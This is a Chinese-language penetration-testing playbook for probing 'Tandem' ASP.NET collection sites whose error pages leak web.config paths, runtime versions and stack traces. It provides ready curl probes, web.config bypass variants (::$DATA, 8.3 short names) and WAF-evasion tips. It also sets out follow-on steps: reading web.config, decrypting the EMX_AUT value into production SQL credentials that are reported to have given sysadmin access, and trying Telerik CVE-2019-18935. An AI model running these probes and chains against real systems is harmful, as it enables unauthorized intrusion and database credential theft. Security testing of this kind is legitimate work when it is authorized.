# Tandem 系 ASP.NET 配置错误黄页 → 物理路径 / 运行时版本 / 内部堆栈泄露（纯 GET）

同一根因（`customErrors=Off`）的通用打法见 KB
`aspnet-customerrors-off-yellow-screen-stacktrace-sourcepath`（WebForms，POST + ViewState MAC / 非 base64 隐藏字段触发）。
本条目是 Tandem 系业务站点的 **纯 GET** 变体，已覆盖两种实测过的部署形态：

- **形态 A：`/Tandem/` 虚拟目录**（催收·收款业务系统）——页面存在未处理异常 / 配置解析错误，返回 **500** 黄页，直接给 web.config 物理路径 + 行号 + .NET/ASP.NET 精确版本。
- **形态 B：`/mdu/` 虚拟目录**（Émerix Tandem「Módulo de Usuarios」，IIS7 + F5 ASM 前置）——对任意不存在的 `.aspx` 返回 **404** 黄页：虽无物理路径，但给**逐字节一致的精确运行时版本**与 `System.Web` 内部完整调用堆栈（`HttpException` → `BuildManager` / `PageHandlerFactory`）。

> 关键经验：**404 也可能是真黄页**。判据是正文里有没有 `Server Error in '/<App>' Application.` 与 `Version Information:` 行，不要一看 404 就当阴性对照放过。

## 一、前置条件

- 目标为 Tandem 系 ASP.NET 站点，典型挂在 `/Tandem/` 或 `/mdu/` 虚拟目录，子应用名固定（`usuarios` / `seguridad` / `operacional` / `login` …）。
- 站点 `web.config` 的 `customErrors` 为 `Off`（或 `RemoteOnly` 且请求被反代回环命中），且未配置有效 `defaultRedirect`。
- 零认证：不需要账号 / Cookie / Token，公网匿名可达即可。
- 本机有 fake-ip 或企业代理时，curl 必须加 `--noproxy '*'`（否则会拿到代理页，误判为 200 或自造 404）。
- 形态 B 前置 F5 ASM 只放行 `.aspx` 形态路径；裸目录请求会被 9819B 的 `Solicitud Rechazada` 拦截，故直接请求子应用下的 `default.aspx`。

## 二、复现步骤

### 形态 A（`/Tandem/`）：拿物理路径与框架版本

#### 1) 核心一发

```bash
HOST=<目标域名>

curl -sk --noproxy '*' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36' \
  -D hdr_usuarios.txt -o usuarios.html \
  -w '%{http_code} %{size_download}\n' \
  "https://$HOST/Tandem/usuarios/default.aspx"

grep -aiE 'Configuration Error|web\.config line|\.NET Framework Version|ASP\.NET Version' usuarios.html
```

实测回显形态：

```
HTTP/1.1 500 Internal Server Error
Content-Type: text/html
(约 5 KB)

Configuration Error
Description: An error occurred during the processing of a configuration file
required to service this request. ...
Parser Error Message: ...
Source File: <盘符>:\tandem\usuarios\web.config    Line: 103
Version Information: Microsoft .NET Framework Version:2.0.50727.9066; ASP.NET Version:2.0.50727.9066
```

要点：这是 **配置解析错误**（不是页面异常），连页面逻辑都不用碰，路径和行号直接落在正文里。

#### 2) 换子应用确认异常栈（证明 customErrors=Off 是全站属性）

```bash
for p in seguridad operacional; do
  curl -sk --noproxy '*' \
    -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36' \
    -o "$p.html" -w "$p %{http_code} %{size_download}\n" \
    "https://$HOST/Tandem/$p/default.aspx"
done

grep -aiE "Server Error in '/Tandem'|Exception Details|Stack Trace|NullReferenceException" seguridad.html operacional.html
```

实测回显形态：

```
HTTP/1.1 500 Internal Server Error
(约 4.6 KB)

Server Error in '/Tandem' Application.
Exception Details: System.NullReferenceException: Object reference not set to an instance of an object.
Stack Trace:
[NullReferenceException: ...]
    ...
```

注意：ASP.NET 2.0 的黄页常只给 `Stack Trace:` 段而没有 `.cs:line N`（方法体被内联/无 pdb 时），此时定性靠 `Exception Details` + `Stack Trace` 两段存在即可，别因为没有 `.cs:line` 就判否。

#### 3) 阴性对照（必做）

```bash
curl -sk --noproxy '*' -o rnd.html -w '%{http_code} %{size_download}\n' \
  "https://$HOST/Tandem/Zz.Random.axd"
grep -ai 'The resource cannot be found' rnd.html
```

```
HTTP/1.1 404 Not Found (约 2.7 KB)
The resource cannot be found.
```

只有对照为 404 + "The resource cannot be found."，才能确认上面的 500 是应用真实异常页，而不是站点统一的软 404 / 自定义错误页。

### 形态 B（`/mdu/`，Émerix Tandem Módulo de Usuarios + IIS7 + F5 ASM）：404 黄页泄露版本与堆栈

#### 1) 单发定性（核心）

```bash
curl -sk --noproxy '*' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36' \
  -o mdu.html -w '%{http_code} %{size_download}\n' \
  "https://$HOST/mdu/usuarios/default.aspx"

grep -aiE "Server Error in '/mdu'|Version Information|HttpException|BuildManager|PageHandlerFactory|Requested URL" mdu.html
```

实测回显形态（2026-11-09，`mdu.<domain>`）：

```
HTTP/1.1 404 Not Found
(3973 B)

Server Error in '/mdu' Application.
The resource cannot be found.
Requested URL: /mdu/usuarios/default.aspx
Version Information: Microsoft .NET Framework Version:2.0.50727.8806; ASP.NET Version:2.0.50727.5491

<!-- [HttpException]: The file '/mdu/usuarios/default.aspx' does not exist.
     at System.Web.UI.Util.CheckVirtualFileExists ...
     at System.Web.UI.PageHandlerFactory.GetHandlerHelper ...
     ... -->
```

判据：**即使 HTTP 状态是 404**，只要正文同时含
`Server Error in '/mdu' Application.` + `Version Information: Microsoft .NET Framework Version:...; ASP.NET Version:...`
（+ 可选 HTML 注释里的 `[HttpException]` / `BuildManager` / `PageHandlerFactory` 堆栈），
就说明 customErrors=Off 成立、匿名者可读到精确运行时版本与内部调用栈。

#### 2) 多子应用确认是应用级属性（非单页偶发）

```bash
for p in usuarios seguridad operacional login; do
  curl -sk --noproxy '*' -o "mdu_$p.html" -w "$p %{http_code} %{size_download}\n" \
    "https://$HOST/mdu/$p/default.aspx"
done
grep -ahoE 'Microsoft \.NET Framework Version:[0-9.]+; ASP\.NET Version:[0-9.]+' mdu_*.html | sort -u
```

实测：`/mdu/usuarios/`(3973B)、`/mdu/seguridad/`(3975B)、`/mdu/operacional/`(3979B)、`/mdu/login/`(3968B) 均 404，且 `Version Information` 行逐字节一致 ⇒ 全站属性。

#### 3) 旁证与边界（必做）

```bash
# 旁证：随机不存在的 .axd —— 仍是同一 '/mdu' 应用错误页，带同一版本行（真 ASP.NET 错误页，不是软 404）
curl -sk --noproxy '*' -o rnd.html -w '%{http_code} %{size_download}\n' \
  "https://$HOST/mdu/Zz.Random.axd"
grep -aiE "The resource cannot be found|Version Information" rnd.html

# 边界：web.config 及其变体不可读（应为 IIS 静态 404，非 XML）
for p in web.config Web.config web%2Econfig 'web.config%20' 'web.config//' 'web~1.con' 'WEB~1.CON' 'web.config::$DATA' 'login/web.config'; do
  curl -sk --noproxy '*' -o /dev/null -w "$p %{http_code} %{size_download}\n" "https://$HOST/mdu/$p"
done
```

实测：`GET /mdu/Zz.Random.axd` → 404 / 2784B，`The resource cannot be found.`，**仍含同一 Version Information 行**；
9 个 web.config 变体全部 404 / 1677–1680B，正文为 IIS 静态 `404 - File or directory not found.`（非 XML）
⇒ 物理路径、`EMX_AUT` 连接串未取得，影响边界止于版本与堆栈。

## 三、判定清单

| 观察 | 结论 |
|---|---|
| 500 + `Configuration Error` + `...\web.config  Line: N` + `Version Information` | 形态 A 成立；拿到物理路径 + 行号 + 精确版本 |
| 500 + `Server Error in '/<App>' Application.` + `Exception Details` + `Stack Trace:` | 成立，且证明未处理异常向匿名者回显 |
| **404** + `Server Error in '/<App>' Application.` + `Version Information`（± `[HttpException]` 堆栈） | **形态 B 成立**；没有物理路径，但版本 + 内部堆栈已泄 |
| 404 + 只有 IIS 静态 `404 - File or directory not found.`、无 `Version Information` | 不是 ASP.NET 应用错误页（可能虚拟目录/应用名错，或 customErrors=On） |
| 500 + 只有 `Runtime Error` 标题、无堆栈 | defaultRedirect 无效，价值低 |
| 200 + 通用错误页（"Ha ocurrido un error" 之类） | customErrors=On/RemoteOnly 或 global.asax 兜底 → 改看 302 Location（见 KB `aspnet-webforms-globalerror-302-location-request-context-lea`） |
| 连接重置 / 代理页 | 漏 `--noproxy '*'` 或前置 WAF 拦裸 curl，换浏览器 UA 降速重试 |
| 裸目录请求被 `Solicitud Rechazada` 拦截（F5 ASM） | 请求 `.aspx` 形态路径，不要打裸目录 |

## 四、泄露出的锚点怎么用

1. **物理路径**（仅形态 A）`<盘符>:\tandem\<子目录>\web.config`
   - 配合任意文件读 / 目录穿越 / SMB 共享 / SQL 侧读文件，第一目标就是这份 `web.config`。
   - Tandem 的 `EMX_AUT` 值是 3DES-CBC 加密的配置，离线可还原出 SQL 连接串（含 `prod_User / prod_Password / prod_Server`），见 KB `tandem-emx-aut-3des-sql-cred-multi-instance-sysadmin`（该打法已实测：单口令拿下同主机多命名实例 sysadmin）。
   - 也可据此猜 bin 目录、`App_Data`、`.bak` 备份与机器名。
2. **运行时版本**（两种形态都有）
   - 锁定为 2005/2008 世代运行时（实测过的两个精确值：`2.0.50727.9066`、`2.0.50727.8806` / ASP.NET `2.0.50727.5491`）→ 优先排查 Telerik RadAsyncUpload（CVE-2019-18935 类）、.NET 2.0 老组件、machineKey 明文/固定、ViewState 无 MAC 等老链。
   - 反向用途：直接否决一切需要 .NET 4.x gadget（如 ysoserial.net 的 TypeConfuseDelegate 部分链）的臆想，避免在错误方向上浪费请求。
3. **内部堆栈**（形态 B）
   - `HttpException → System.Web.UI.Util.CheckVirtualFileExists → PageHandlerFactory.GetHandlerHelper → BuildManager` 这类帧说明是标准 WebForms 处理管线，可用于确认应用池/框架世代；无 `.cs:line` 与物理路径，别据此臆造。

## 五、注意

- Tandem 各部署的盘符/目录与虚拟目录名不一定相同（已见 `/Tandem/`、`/mdu/`），正文按实际回显记录，不要套模板。
- 纯读、不改变目标状态；建议 ≥1s/请求，避免触发 WAF。
- 形态 B 的 404 极易被误判成"页面不存在"而漏掉——务必把 `Version Information` 行作为判据。